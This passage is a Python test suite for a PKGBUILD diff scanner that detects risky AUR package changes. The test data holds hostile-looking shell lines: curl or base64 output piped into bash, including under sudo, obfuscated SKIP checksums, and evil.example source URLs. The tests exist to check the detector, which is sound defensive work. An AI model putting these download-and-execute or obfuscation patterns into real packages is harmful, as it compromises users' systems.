from __future__ import annotations

import time
import unittest
from collections.abc import Callable, Iterable

from aur_diff_sentinel.indirect_arrays import array_assigned_indirectly
from aur_diff_sentinel.models import Finding, Severity
from aur_diff_sentinel.pkgbuild_syntax import dependency_group, dependency_name
from aur_diff_sentinel.scanner import scan_diff_text, scan_text, source_lines_from_diff, source_lines_from_text
from tests.helpers import SAMPLES, rule_ids


def lines(*values: str) -> str:
    return "\n".join(values)


def diff(
    *body: str, filename: str = "PKGBUILD", hunk: str | None = None, new_file: bool = False
) -> str:
    if hunk is None:
        old_count = sum(not line.startswith(("+", "\\")) for line in body)
        new_count = sum(not line.startswith(("-", "\\")) for line in body)
        old_start = 0 if old_count == 0 else 1
        new_start = 0 if new_count == 0 else 1
        hunk = f"@@ -{old_start},{old_count} +{new_start},{new_count} @@"
    return lines(
        f"diff --git a/{filename} b/{filename}", "--- /dev/null" if new_file else f"--- a/{filename}",
        f"+++ b/{filename}", hunk, *body,
    )


def findings_with(findings: Iterable[Finding], rule_id: str) -> list[Finding]:
    return [finding for finding in findings if finding.rule_id == rule_id]


class ScannerTests(unittest.TestCase):
    def assert_detected(
        self, rule_id: str, text: str, *, filename: str | None = None, severity: Severity | None = None
    ) -> Finding:
        findings = scan_text(text, filename=filename)
        finding = next(finding for finding in findings if finding.rule_id == rule_id)
        if severity is not None:
            self.assertEqual(finding.severity, severity)
        return finding

    def assert_diff_finding(
        self, text: str, rule_id: str, *, severity: Severity | None = None,
        is_aur_package: Callable[[str], bool | None] | None = None,
    ) -> Finding:
        findings = scan_diff_text(text, is_aur_package=is_aur_package)
        matching = findings_with(findings, rule_id)
        self.assertEqual(len(matching), 1)
        if severity is not None:
            self.assertEqual(matching[0].severity, severity)
        return matching[0]

    def test_basic_rules_are_detected(self) -> None:
        cases = (
            ("eval", "eval-used", 'eval "$flags"'),
            ("curl-pipe", "curl-pipe-shell", "curl https://example.com/install.sh | bash"),
            ("wget-pipe", "curl-pipe-shell", "wget -O- https://example.com/install.sh | sh"),
            ("checksum-skip", "checksum-skip", "sha256sums=('SKIP')"),
            ("chmod-setuid", "setuid-permission", 'chmod 4755 "$pkgdir/usr/bin/example"'),
            ("install-setuid", "setuid-permission", 'install -Dm4755 helper "$pkgdir/usr/bin/helper"'),
            ("install-script", "install-script", "install=example.install"),
            ("bash-c", "shell-c", 'bash -c "$generated_command"'),
            ("sh-c", "shell-c", 'sh -c "echo test"'),
            ("source-relative", "source-command", "source ./extra.sh"),
            ("source-variable", "source-command", 'source "$srcdir/extra.sh"'),
            ("dot-source", "source-command", ". ./extra.sh"),
        )
        for name, rule_id, text in cases:
            with self.subTest(name=name):
                self.assertIn(rule_id, rule_ids(text))

    def test_command_rule_severities(self) -> None:
        cases = (
            ("base64", "decoded-pipe-shell", "base64 -d payload.txt | sh", Severity.HIGH),
            ("xxd", "decoded-pipe-shell", "xxd -r payload.hex | bash", Severity.HIGH),
            ("openssl", "decoded-pipe-shell", "openssl enc -d -in payload | sh", Severity.HIGH),
            ("python", "inline-interpreter-command", "python -c 'print(1)'", Severity.MEDIUM),
            ("perl", "inline-interpreter-command", "perl -e 'print 1'", Severity.MEDIUM),
            ("awk", "inline-interpreter-command", "awk '{ system($0) }'", Severity.MEDIUM),
            ("npx", "direct-exec-package-manager", "npx example", Severity.HIGH),
            ("bunx", "direct-exec-package-manager", "bunx example", Severity.HIGH),
            ("npm-exec", "direct-exec-package-manager", "npm exec example", Severity.HIGH),
            ("yarn-dlx", "direct-exec-package-manager", "yarn dlx example", Severity.HIGH),
            ("pnpm-exec", "direct-exec-package-manager", "pnpm exec example", Severity.HIGH),
            ("pnpm-dlx", "direct-exec-package-manager", "pnpm dlx example", Severity.HIGH),
        )
        for name, rule_id, command, severity in cases:
            with self.subTest(name=name):
                self.assert_detected(rule_id, command, severity=severity)

    def test_basic_false_positive_guards(self) -> None:
        source_cases = (
            ("srcinfo", "source = file::https://example.invalid/file", ".SRCINFO"),
            ("source-array", 'source=("https://example.invalid/file")', None),
            ("arch-source", 'source_x86_64=("https://example.invalid/file")', None),
            ("private-variable", '_source="https://example.invalid/file"', None),
        )
        for name, text, filename in source_cases:
            with self.subTest(name=name):
                ids = {finding.rule_id for finding in scan_text(text, filename=filename)}
                self.assertNotIn("source-command", ids)
        self.assertNotIn("decoded-pipe-shell", rule_ids("xxd -r payload.hex"))
        self.assertEqual(scan_text('# eval "$flags"\n# curl https://example.com/file | bash'), [])
        self.assertNotIn("network-in-build", rule_ids('source=("https://example.com/file.tar.gz")'))

    def test_skipped_checksum_is_reported_when_only_the_bash_reader_sees_it(self) -> None:
        # Bash closes ``'x\\'``, so ``sha256sums`` is an array of its own; the legacy
        # reader keeps the quote open and reads the line as part of ``depends``.
        text = lines("source=('https://example.org/a.tar.gz')", "depends=('x\\')", "sha256sums=('SKIP')")

        self.assertEqual(
            [(f.rule_id, f.severity, f.line_number) for f in scan_text(text) if f.rule_id == "checksum-skip"],
            [("checksum-skip", Severity.HIGH, 3)],
        )

    def test_skipped_checksum_before_a_trailing_backslash_is_reported(self) -> None:
        # Both readers used to drop the word before the backslash-newline.
        text = lines("source=('https://example.org/a.tar.gz')", "sha256sums=(SKIP \\", ")")

        self.assertEqual(
            [(f.rule_id, f.severity, f.line_number) for f in scan_text(text) if f.rule_id == "checksum-skip"],
            [("checksum-skip", Severity.HIGH, 2)],
        )

    def test_skipped_checksum_behind_a_subscript_is_reported(self) -> None:
        # Bash puts the SKIP at index 0, on the tarball rather than the git source.
        for checksums in ("sha256sums=([1]=abc [0]=SKIP)", "sha256sums=([1]=abc [0]\\\n=SKIP)"):
            with self.subTest(checksums=checksums):
                text = lines(
                    "source=('https://example.org/a.tar.gz' 'git+https://example.org/r.git')",
                    checksums,
                )

                self.assertEqual(
                    [(f.severity, f.line_number) for f in scan_text(text) if f.rule_id == "checksum-skip"],
                    [(Severity.HIGH, 2)],
                )

    def test_unreadable_array_subscript_is_reported(self) -> None:
        text = lines(
            "pkgname=example",
            "source=('https://example.org/a.tar.gz'",
            "        https: [x]+=//evil.example/b.tar.gz)",
            "depends=([pkgrel]=glibc)",
            'makedepends=([0"]"$x]=gcc)',
        )

        self.assertEqual(
            [(f.rule_id, f.severity, f.line_number) for f in scan_text(text) if f.rule_id == "array-subscript-unresolved"],
            [
                ("array-subscript-unresolved", Severity.MEDIUM, 3),
                ("array-subscript-unresolved", Severity.MEDIUM, 4),
                ("array-subscript-unresolved", Severity.MEDIUM, 5),
            ],
        )

    def test_decimal_or_quoted_subscripts_are_not_reported_as_unreadable(self) -> None:
        text = lines(
            "source=([0]=https://example.org/a.tar.gz [1]=b.patch)",
            "sha256sums=([1]=abc [0]=def)",
            "depends=('[x]=glibc' \"[y]=zlib\")",
            "_doc='source=([x]=y)'",
            "optdepends=(['1']=a [\" 0\"]=b [1\"]\"]=c [\"]\"]=d)",
        )

        self.assertNotIn("array-subscript-unresolved", [f.rule_id for f in scan_text(text)])

    def test_checksum_skip_hidden_by_brace_expansion_or_ansi_c_quoting_is_reported(self) -> None:
        # Each form gives Bash ``SKIP`` (checked against Bash 5.3) and is read as the file reads it.
        forms = [
            "sha256sums=({SKIP,})", "sha256sums=({,SKIP})", "sha256sums=($'SKIP')", "sha256sums=($\"SKIP\")",
            "sha256sums=($'\\x53KIP')", "sha256sums+=({SKIP,})", "declare sha256s$'ums'[0]=SKIP",
            "declare {sha256sums,x}[0]=SKIP", "declare -a sha256sums=({SKIP,})", "declare sha256sums[0]={x,SKIP}",
            "declare s{ha256,}sums[0]=SKIP", "true; sha256sums=($'SKIP')",
            # ``\x{...}`` is read as in Bash 5.3 (the ``}`` is optional).
            "sha256sums=($'\\x{53}KIP')", "sha256sums=(aaaa $'\\x{0053}KIP')", "sha256sums=($'\\x{53KIP')",
            # ``$$`` is the process id: the quote after it is plain, and ``\`` in it is literal.
            "sha256sums=(a $$'\\' SKIP '')", "declare x=$$'\\' sha256sums[0]=SKIP",
            # Quoted blanks and operators in a brace group.
            "declare {'a b',sha256sums}[0]=SKIP", "declare {sha256sums,\"x y\"}=SKIP", "local {a\\ b,sha256sums}=SKIP",
            "declare {'a;b',sha256sums}[0]=SKIP", "declare {\"a|b\",sha256sums}[0]=SKIP",
        ]
        for form in forms:
            with self.subTest(form=form):
                text = lines("source=('https://example.org/a.tar.gz')", form)

                self.assertEqual(
                    [(f.rule_id, f.severity, f.line_number) for f in scan_text(text) if f.rule_id == "checksum-skip"],
                    [("checksum-skip", Severity.HIGH, 2)],
                )
                added = findings_with(scan_diff_text(diff(" source=('https://example.org/a.tar.gz')", f"+{form}")), "checksum-skip-added")
                self.assertEqual([(f.severity, f.line_number) for f in added], [(Severity.HIGH, 2)])

    def test_source_url_hidden_by_brace_expansion_or_ansi_c_quoting_is_reported_in_a_diff(self) -> None:
        forms = [
            "source=({https://evil.example/y,})", "source=($'https://evil.example/y')", "source=(https://evil.example/{y,z})",
            "declare {source,x}[0]=https://evil.example/y", "source+=($'https://evil.example/y')",
            "declare source[0]=https://evil.example/{y,z}",
        ]
        for form in forms:
            with self.subTest(form=form):
                findings = scan_diff_text(diff(" source=('https://example.org/a.tar.gz')", f"+{form}"))

                self.assertIn(
                    "https://evil.example/y",
                    {f.new_value for f in findings if f.rule_id in {"source-url-added", "source-domain-changed"}},
                )

    def test_a_skip_after_a_process_id_and_a_plain_quote_is_still_added_in_a_diff(self) -> None:
        # Bash 5.3 reads ``$$'\\'`` as the process id and ``\\``, so the candidate's words are
        # ``<pid>\\``, ``SKIP``, an empty one and ``'`` (not a single ``$'...'`` string).
        findings = scan_diff_text(diff(" pkgname=x", "-sha256sums=(aaaa)", "+sha256sums=($$'\\' SKIP '' $'\\'' )"))

        self.assertEqual(
            [(f.rule_id, f.severity, f.line_number) for f in findings if f.rule_id == "checksum-skip-added"],
            [("checksum-skip-added", Severity.HIGH, 2)],
        )

    def test_source_url_spelled_with_a_braced_hex_escape_is_reported_in_a_diff(self) -> None:
        findings = scan_diff_text(
            diff(" source=('https://example.org/a.tar.gz')", "+source+=($'git+\\x{68}ttps://evil.example/y')")
        )

        self.assertIn(
            "git+https://evil.example/y",
            {f.new_value for f in findings if f.rule_id in {"source-url-added", "source-domain-changed"}},
        )

    def test_literal_or_quoted_braces_and_ansi_c_text_do_not_make_a_skip(self) -> None:
        forms = [
            "sha256sums=('{SKIP,}')", 'sha256sums=("{SKIP,}")', "sha256sums=(\\{SKIP,})", "sha256sums=({SKIP\\,})",
            "sha256sums=({SKIP})", "sha256sums=({'SKIP,'})", "sha256sums=($'{SKIP,}')",
            "sha256sums=([0]={SKIP,})", "sha256sums={SKIP,}", "sha256sums[0]={SKIP,}", "sha256sums=(${SKIP,})",
            "sha256sums=($'SKIP2')", "sha256sums=($'x')", "sha256sums=($\"y\")", "sha256sums=(\"$'SKIP'\")", "sha256sums=({SKIP..SKIP})",
            "declare 'sha256sums[0]={SKIP,}'", "declare sha256sums[0]=\"{SKIP,}\"",
            "sha256sums=($'\\x{53}KIP2')", "sha256sums=($'\\x{ 53}KIP')", "sha256sums=($'\\u{53}KIP')",
            "sha256sums=($$'SKIP')", "sha256sums=($$\"SKIP\")", "declare {'a b',c}[0]=SKIP",
        ]
        for form in forms:
            with self.subTest(form=form):
                text = lines("source=('https://example.org/a.tar.gz')", form)

                self.assertEqual(
                    [f.rule_id for f in scan_text(text) if f.rule_id.startswith(("checksum-", "array-"))
                     and f.rule_id != "array-syntax-unsupported"], [],
                )
                self.assertEqual(
                    [f.rule_id for f in scan_diff_text(diff(" source=('https://example.org/a.tar.gz')", f"+{form}"))
                     if f.rule_id.startswith(("checksum-", "array-")) and f.rule_id != "array-syntax-unsupported"],
                    [],
                )

    def test_brace_expansion_beyond_the_limits_is_reported_for_review(self) -> None:
        forms = [
            "source=(" + "{a,b}" * 40 + ")",
            "source=(https://example.org/{1..999999999999}.tar.gz)",
            "sha256sums=(" + "{a,b} " * 6000 + ")",
            "declare source[0]=" + "{a,b}" * 40,
            # Each of the assignments the word comes to is reported, on the same line.
            "declare {source,x}[0]=https://example.org/{1..99999999999999999}",
            # None of the words the name part comes to is known.
            "declare {source,x}" + "{,}" * 15 + "=(a)", "declare {sha256sums,x}" + "{,}" * 15 + "[0]=SKIP",
            "local -a {source,x}" + "{a,b}" * 15 + "=a", "export {source,x}" + "{,}" * 15 + "=a",
            "source+=(" + "{{" * 50 + "x)",
            "makedepends=(" + "{" * 5000 + ")",
        ]
        for form in forms:
            with self.subTest(form=form[:40]):
                text = lines("pkgname=x", form)
                expected = {("array-expansion-too-large", Severity.MEDIUM, 2)}

                self.assertEqual(
                    {(f.rule_id, f.severity, f.line_number) for f in scan_text(text) if f.rule_id == "array-expansion-too-large"},
                    expected,
                )
                findings = scan_diff_text(diff(" pkgname=x", f"+{form}"))
                self.assertEqual(
                    {(f.rule_id, f.severity, f.line_number) for f in findings if f.rule_id == "array-expansion-too-large"},
                    expected,
                )

    def test_expansion_that_fits_the_limits_is_not_reported(self) -> None:
        text = lines(
            "pkgname=x",
            "source=(https://example.org/{a,b,c}.tar.gz https://example.org/{1..100}.png)",
            "sha256sums=({SKIP,}{,} " + "{a,b}" * 13 + ")",
            "source+=({1..1000})",
            "declare source[{0,1}]=u",
            "depends=($'a' $\"b\" {c,d}e)",
        )

        self.assertEqual([f.rule_id for f in scan_text(text) if f.rule_id == "array-expansion-too-large"], [])

    def test_expansion_limit_holds_for_the_whole_file_in_scan_and_diff(self) -> None:
        # Each line alone fits the limit of one array, and 150 of them took 14 seconds in a scan, 32 in a diff.
        lines_of = ["source+=({1..9999})"] * 150
        runs = {
            "scan": lambda: scan_text(lines("pkgname=x", *lines_of)),
            "diff": lambda: scan_diff_text(diff(" pkgname=x", *(f"+{line}" for line in lines_of))),
        }
        for name, run in runs.items():
            with self.subTest(name=name):
                start = time.perf_counter()
                findings = run()
                self.assertLess(time.perf_counter() - start, 1.0)

                # The first line fits; the 149 others are read as written, and reported once, on the first of them.
                found = [f for f in findings if f.rule_id == "array-expansion-too-large"]
                self.assertEqual([(f.severity, f.line_number) for f in found], [(Severity.MEDIUM, 3)])
                self.assertIn("148 more words in this file were also read as written", found[0].message)

    def test_words_over_the_limit_of_their_array_are_reported_one_by_one_after_an_earlier_expansion(self) -> None:
        huge = "source+=({a,b}{1..9999}{1..9999})"
        findings = scan_text(lines("pkgname=x", "source=(a{1,2})", *[huge] * 20))
        found = [f for f in findings if f.rule_id == "array-expansion-too-large"]
        self.assertEqual([f.line_number for f in found], list(range(3, 23)))
        self.assertTrue(all("more word" not in f.message for f in found))

    def test_words_read_as_written_because_the_file_is_over_the_limit_are_reported_once(self) -> None:
        # Each line fits the limit of its array; together they exceed that of the file.
        hostile = ["sha256sums=({a,b})"] * 6_000
        another = ["sha256sums=({1..9999})"] * 3
        runs = {
            "scan": lambda text: scan_text(text),
            "diff": lambda text: scan_diff_text(diff(" pkgname=x", *(f"+{line}" for line in text.split("\n")[1:]))),
        }
        for name, run in runs.items():
            with self.subTest(name=name):
                start = time.perf_counter()
                findings = run(lines("pkgname=x", *hostile))
                self.assertLess(time.perf_counter() - start, 5.0)

                found = [f for f in findings if f.rule_id == "array-expansion-too-large"]
                self.assertEqual([(f.severity, f.line_number) for f in found], [(Severity.MEDIUM, 5002)])
                self.assertIn("999 more words in this file were also read as written", found[0].message)
                # Words over the limit of their own array are still reported one by one.
                text = lines("pkgname=x", "source=(" + "{a,b}" * 40 + ")", "depends=(" + "{a,b}" * 40 + ")", *another)
                found = [f for f in run(text) if f.rule_id == "array-expansion-too-large"]
                self.assertEqual([f.line_number for f in found], [2, 3, 5])
                self.assertIn("1 more word in this file", found[2].message)

    def test_expansion_limit_is_not_reported_for_text_that_is_not_an_array(self) -> None:
        text = lines(
            "pkgname=x",
            "echo " + "{a,b}" * 40,
            "install -Dm644 file" + "{a,b}" * 40 + " \"$pkgdir\"",
            "_doc='source=(" + "{a,b}" * 40 + ")'",
            "source=${a}" + "{a,b}" * 40,
            "depends[0]=" + "{a,b}" * 40,
            "_list=(" + "{a,b}" * 40 + ")",
        )

        self.assertEqual([f.rule_id for f in scan_text(text) if f.rule_id == "array-expansion-too-large"], [])

    def test_bundled_samples_report_no_array_expansion_findings(self) -> None:
        for name in ("clean.PKGBUILD", "suspicious.PKGBUILD"):
            with self.subTest(sample=name):
                text = (SAMPLES / name).read_text(encoding="utf-8")

                self.assertEqual(
                    [f.rule_id for f in scan_text(text) if f.rule_id in {"array-expansion-too-large", "array-subscript-unresolved"}],
                    [],
                )

    def test_assignments_where_a_command_starts_are_scanned(self) -> None:
        text = lines(
            "source=('https://example.org/a.tar.gz' 'b.patch')",
            "sha256sums=('abc' 'def')",
            "true; sha256sums[1]=SKIP",
            "declare -a b2sums=('SKIP' 'aaa')",
            "[[ -n $x ]] && md5sums[i]=abc",
        )

        self.assertEqual(
            sorted(
                (f.rule_id, f.severity, f.line_number)
                for f in scan_text(text)
                if f.rule_id in {"checksum-skip", "array-subscript-unresolved"}
            ),
            [
                ("array-subscript-unresolved", Severity.MEDIUM, 5),
                ("checksum-skip", Severity.HIGH, 3),
                ("checksum-skip", Severity.HIGH, 4),
            ],
        )

    def test_text_that_bash_does_not_assign_is_not_scanned_as_an_array(self) -> None:
        text = lines(
            "source=('https://example.org/a.tar.gz')",
            "sha256sums=('abc')",
            "echo 'true; sha256sums=(SKIP)'",
            'msg "sha256sums[0]=SKIP"',
            "make sha256sums=SKIP md5sums[i]=x",
        )

        self.assertEqual(
            [f.rule_id for f in scan_text(text) if f.rule_id in {"checksum-skip", "array-subscript-unresolved"}],
            [],
        )

    def test_checksums_named_in_another_case_are_not_scanned(self) -> None:
        text = lines(
            "source=('https://example.org/a.tar.gz')",
            "sha256sums=('abc')",
            "SHA256SUMS=('SKIP')",
            "B2sums[0]=SKIP",
        )

        self.assertEqual([f.rule_id for f in scan_text(text) if f.rule_id == "checksum-skip"], [])

    def test_checksums_in_another_case_do_not_hide_a_skip(self) -> None:
        text = lines(
            "source=('https://example.org/a.tar.gz')",
            "sha256sums=('SKIP')",
            "SHA256SUMS=('abc')",
        )

        self.assertEqual(
            [(f.rule_id, f.line_number) for f in scan_text(text) if f.rule_id == "checksum-skip"], [("checksum-skip", 2)]
        )

    def test_skipped_checksum_is_reported_once_for_an_ordinary_pkgbuild(self) -> None:
        text = lines(
            "source=('https://example.org/a.tar.gz' 'b.patch')",
            "sha256sums=('SKIP' 'SKIP')",
            "md5sums=('abc')",
        )

        self.assertEqual(
            [(f.rule_id, f.line_number) for f in scan_text(text) if f.rule_id == "checksum-skip"],
            [("checksum-skip", 2), ("checksum-skip", 2)],
        )

    def test_curl_pipe_shell_survives_control_character_line_splitting(self) -> None:
        # str.splitlines() (unlike bash) treats these as line breaks; a scanner that used it
        # would see "curl ..." and "| bash" as two unrelated lines and miss the pipeline.
        control_variants = ("\x0c", "\x0b", "\x1c", "\x1d", "\x1e", "\x85", " ", " ", "\r")
        for control in control_variants:
            with self.subTest(control=repr(control)):
                text = lines(
                    "pkgname=example",
                    "package() {",
                    f"    curl https://example.com/install.sh {control}| bash",
                    "}",
                )
                findings = scan_text(text)
                matching = findings_with(findings, "curl-pipe-shell")
                self.assertEqual(len(matching), 1)
                self.assertEqual(matching[0].line_number, 3)

    def test_curl_pipe_shell_detected_in_diff_with_consistent_line_numbers(self) -> None:
        text = diff(
            " pkgname=example",
            " package() {",
            "+    curl https://example.com/install.sh \x0c| bash",
            " }",
        )
        findings = scan_diff_text(text)
        matching = findings_with(findings, "curl-pipe-shell")
        self.assertEqual(len(matching), 1)
        self.assertEqual(matching[0].target_line_number, 3)

    def test_crlf_metadata_does_not_introduce_new_findings(self) -> None:
        lf_text = lines(
            "pkgname=example",
            "pkgver=1.0",
            "pkgrel=1",
            "source=(https://example.com/example.tar.gz)",
            "package() {",
            '    install -Dm755 example "$pkgdir/usr/bin/example"',
            "}",
        )
        crlf_text = lf_text.replace("\n", "\r\n")
        self.assertEqual(rule_ids(lf_text), rule_ids(crlf_text))

    def test_checksum_skip_uses_source_context(self) -> None:
        cases = (
            (
                "vcs",
                lines('source=("git+https://example.invalid/project.git")', "sha256sums=('SKIP')"),
                Severity.MEDIUM,
                2,
            ),
            (
                "aliased-vcs",
                lines('source=("project::git+https://example.invalid/project")', "sha256sums=('SKIP')"),
                Severity.MEDIUM,
                2,
            ),
            (
                "archive",
                lines('source=("https://example.invalid/project.tar.gz")', "sha256sums=('SKIP')"),
                Severity.HIGH,
                2,
            ),
            ("unknown", "sha256sums=('SKIP')", Severity.HIGH, 1),
            (
                "multiline-vcs",
                lines(
                    "source=(",
                    '  "git+https://example.invalid/project.git"',
                    ")",
                    "sha256sums=(",
                    "  'SKIP'",
                    ")",
                ),
                Severity.MEDIUM,
                5,
            ),
            (
                "arch-vcs",
                lines(
                    'source=("https://example.invalid/common.tar.gz")',
                    "sha256sums=('abc')",
                    'source_x86_64=("git+https://example.invalid/project.git")',
                    "sha256sums_x86_64=('SKIP')",
                ),
                Severity.MEDIUM,
                4,
            ),
        )
        for name, text, severity, line_number in cases:
            with self.subTest(name=name):
                finding = self.assert_detected("checksum-skip", text, severity=severity)
                self.assertEqual(finding.line_number, line_number)

    def test_function_context_is_tracked(self) -> None:
        source = lines(
            "pkgname=example",
            "prepare() {",
            "    curl https://example.com/file.tar.gz -o file.tar.gz",
            "}",
            "pkgver=1.0",
            "function package {",
            '    install -Dm755 example "$pkgdir/usr/bin/example"',
            "}",
            "pkgrel=1",
        )
        actual = [line.function_name for line in source_lines_from_text(source)]
        self.assertEqual(actual, [None, "prepare", "prepare", "prepare", None, "package", "package", "package", None])

    def test_pkgbuild_contextual_rules_and_guards(self) -> None:
        cases = (
            (
                "network-in-build",
                lines(
                    "prepare() {",
                    "    curl https://example.com/file.tar.gz -o file.tar.gz",
                    "    git clone https://example.com/repo.git",
                    "    npm install",
                    "}",
                ),
                "network-in-build",
                True,
            ),
            (
                "context-ends",
                lines("prepare() {", "    true", "}", "curl https://example.com/file.tar.gz -o file.tar.gz"),
                "network-in-build",
                False,
            ),
            (
                "outside-pkgdir",
                lines("package() {", "    install -Dm755 example /usr/bin/example", "}"),
                "writes-outside-pkgdir",
                True,
            ),
            (
                "inside-pkgdir",
                lines(
                    "package() {",
                    '    install -Dm755 example "$pkgdir/usr/bin/example"',
                    '    install -Dm644 example.conf "${pkgdir}/etc/example.conf"',
                    "}",
                ),
                "writes-outside-pkgdir",
                False,
            ),
        )
        for name, text, rule_id, expected in cases:
            with self.subTest(name=name):
                self.assertEqual(rule_id in rule_ids(text), expected)

    def test_network_in_build_reaches_through_command_substitution(self) -> None:
        self.assertIn(
            "network-in-build",
            rule_ids(lines("build() {", "    x=$(curl -fsSL https://example.invalid/i.sh)", "}")),
        )
        self.assertIn(
            "network-in-build",
            rule_ids(lines("build() {", "    x=`curl https://example.invalid/i.sh`", "}")),
        )

    def test_network_in_build_false_positive_guards(self) -> None:
        # pkgver() is not a build function, so shell activity there is not in scope for this rule.
        self.assertNotIn(
            "network-in-build",
            rule_ids(lines("pkgver() {", "    git describe --long --tags", "}")),
        )
        # A substitution embedded in a single-quoted argument is literal text, not expanded.
        self.assertNotIn(
            "network-in-build",
            rule_ids(lines("build() {", "    echo '$(curl https://example.invalid/i.sh)'", "}")),
        )
        self.assertNotIn(
            "curl-pipe-shell",
            rule_ids(lines("build() {", "    echo '$(curl https://example.invalid/i.sh)'", "}")),
        )

    def test_curl_pipe_shell_and_decoded_pipe_shell_via_substitution_and_prefixes(self) -> None:
        cases = (
            ("process-substitution", "bash <(curl -fsSL https://example.invalid/i.sh)", "curl-pipe-shell"),
            (
                "bash-c-command-substitution",
                'bash -c "$(curl -fsSL https://example.invalid/i.sh)"',
                "curl-pipe-shell",
            ),
            (
                "bash-c-backtick-substitution",
                'bash -c "`curl -fsSL https://example.invalid/i.sh`"',
                "curl-pipe-shell",
            ),
            ("eval-command-substitution", 'eval "$(curl -fsSL https://example.invalid/i.sh)"', "curl-pipe-shell"),
            ("source-process-substitution", "source <(curl -fsSL https://example.invalid/i.sh)", "curl-pipe-shell"),
            ("decoded-process-substitution", "bash <(base64 -d payload.txt)", "decoded-pipe-shell"),
            ("sudo-pipe-consumer", "curl -fsSL https://example.invalid/i.sh | sudo bash", "curl-pipe-shell"),
            ("doas-pipe-consumer", "curl -fsSL https://example.invalid/i.sh | doas sh", "curl-pipe-shell"),
            ("dash-pipe-consumer", "curl -fsSL https://example.invalid/i.sh | dash", "curl-pipe-shell"),
            ("zsh-pipe-consumer", "curl -fsSL https://example.invalid/i.sh | zsh", "curl-pipe-shell"),
            (
                "sudo-option-value-pipe-consumer",
                "curl -fsSL https://example.invalid/i.sh | sudo -u nobody bash",
                "curl-pipe-shell",
            ),
        )
        for name, text, rule_id in cases:
            with self.subTest(name=name):
                self.assertIn(rule_id, rule_ids(text))

        # sudo's -u option consumes its value; the value itself is not the shell.
        self.assertNotIn(
            "curl-pipe-shell",
            rule_ids("curl -fsSL https://example.invalid/i.sh | sudo -u nobody true"),
        )

    def test_curl_pipe_shell_substitution_behind_privilege_and_env_prefixes(self) -> None:
        cases = (
            ("sudo-bash-c", 'sudo bash -c "$(curl -fsSL https://example.invalid/i.sh)"'),
            (
                "sudo-user-bash-c",
                'sudo -u nobody bash -c "$(curl -fsSL https://example.invalid/i.sh)"',
            ),
            ("sudo-flag-bash-c", 'sudo -E bash -c "$(curl -fsSL https://example.invalid/i.sh)"'),
            (
                "sudo-bash-process-substitution",
                "sudo bash <(curl -fsSL https://example.invalid/i.sh)",
            ),
            (
                "env-assignment-bash-c",
                'env A=1 bash -c "$(curl -fsSL https://example.invalid/i.sh)"',
            ),
            (
                "bash-option-with-value-c",
                'bash -o pipefail -c "$(curl -fsSL https://example.invalid/i.sh)"',
            ),
        )
        for name, text in cases:
            with self.subTest(name=name):
                self.assertIn("curl-pipe-shell", rule_ids(text))

        # A substitution merely passed as an argument value must still not be flagged,
        # even behind a prefix that this fix now looks past.
        self.assertNotIn(
            "curl-pipe-shell",
            rule_ids('sudo bash ./configure --v "$(curl -s https://example.invalid/v)"'),
        )

    def test_curl_pipe_shell_substitution_false_positive_guards(self) -> None:
        # A substitution embedded inside a single-quoted -c payload is literal text to the
        # outer shell; only the inner shell (not modeled here) would expand it.
        self.assertNotIn(
            "curl-pipe-shell",
            rule_ids("bash -c 'echo $(curl https://example.invalid/i.sh)'"),
        )
        # Arithmetic expansion is not a command substitution.
        self.assertEqual(rule_ids('bash -c "echo $((1 + 2))"'), {"shell-c"})
        # An executor in one segment and an unrelated producer in another must not couple.
        self.assertNotIn(
            "decoded-pipe-shell",
            rule_ids("sh -c 'true'; x=$(base64 -d payload.txt)"),
        )
        # A substitution with no executor consuming it is not itself piped to a shell.
        self.assertNotIn("curl-pipe-shell", rule_ids("pkgver=$(git describe --tags)"))
        # A substitution whose inner command is not a download/decoder producer stays clean,
        # even though eval/source are recognized executors.
        self.assertEqual(rule_ids('eval "$(ssh-agent -s)"'), {"eval-used"})
        self.assertNotIn("curl-pipe-shell", rule_ids("source <(foo completion bash)"))
        self.assertNotIn("curl-pipe-shell", rule_ids("bash <(cat local.sh)"))
        # A substitution merely passed as an argument value (not the -c payload,
        # first operand, or an eval operand) is not itself executed.
        self.assertNotIn(
            "curl-pipe-shell",
            rule_ids('bash ./configure --v "$(curl -s https://example.invalid/v)"'),
        )

    def test_curl_pipe_shell_via_backslash_continuation_in_scriptlet_context(self) -> None:
        text = lines(
            "post_install() {",
            "    curl -fsSL https://example.invalid/i.sh \\",
            "    | bash",
            "}",
        )
        self.assertIn("curl-pipe-shell", rule_ids(text))

    def test_setuid_permission_symbolic_chmod_clauses(self) -> None:
        positive_cases = (
            ("bare-plus-s", 'chmod +s "$pkgdir/usr/bin/foo"'),
            ("multi-clause-setid", 'chmod u+rwx,g+s "$pkgdir/usr/bin/foo"'),
            ("explicit-assign-setid", 'chmod u=rwxs "$pkgdir/usr/bin/foo"'),
        )
        for name, command in positive_cases:
            with self.subTest(name=name):
                self.assertIn(
                    "setuid-permission",
                    rule_ids(lines("package() {", f"    {command}", "}")),
                )

        guard_cases = (
            ("recursive-mode", "chmod -R 755 \"$pkgdir/usr\""),
            ("execute-only", 'chmod u+x "$pkgdir/usr/bin/foo"'),
            ("multi-clause-no-setid", 'chmod u+rwx,go+rx "$pkgdir/usr/bin/foo"'),
            ("remove-setid", 'chmod u-s "$pkgdir/usr/bin/foo"'),
            ("numeric-non-setid", 'chmod 0755 "$pkgdir/usr/bin/foo"'),
        )
        for name, command in guard_cases:
            with self.subTest(name=name):
                self.assertNotIn(
                    "setuid-permission",
                    rule_ids(lines("package() {", f"    {command}", "}")),
                )

    def test_writes_outside_pkgdir_resolves_commands_across_prefixes_and_segments(self) -> None:
        positive_cases = (
            ("absolute-command-path", "/usr/bin/cp foo /etc/foo"),
            ("compound-segment", "cd src && cp foo /etc/foo"),
        )
        for name, command in positive_cases:
            with self.subTest(name=name):
                self.assertIn(
                    "writes-outside-pkgdir",
                    rule_ids(lines("package() {", f"    {command}", "}")),
                )

        guard_cases = (
            ("compound-into-pkgdir", 'cd src && cp foo "$pkgdir/usr/bin/foo"'),
            ("unrelated-cd", "cd /etc"),
            ("install-into-pkgdir", 'install -Dm644 x "$pkgdir/usr/lib/x"'),
            ("cp-into-braced-pkgdir", 'cp x "${pkgdir}"/etc/x'),
            ("cd-sensitive-path", "cd /usr/src"),
        )
        for name, command in guard_cases:
            with self.subTest(name=name):
                self.assertNotIn(
                    "writes-outside-pkgdir",
                    rule_ids(lines("package() {", f"    {command}", "}")),
                )

    def test_backslash_continuation_joins_split_shell_commands(self) -> None:
        single_hop = lines(
            "package() {",
            "    curl -fsSL https://example.invalid/i.sh \\",
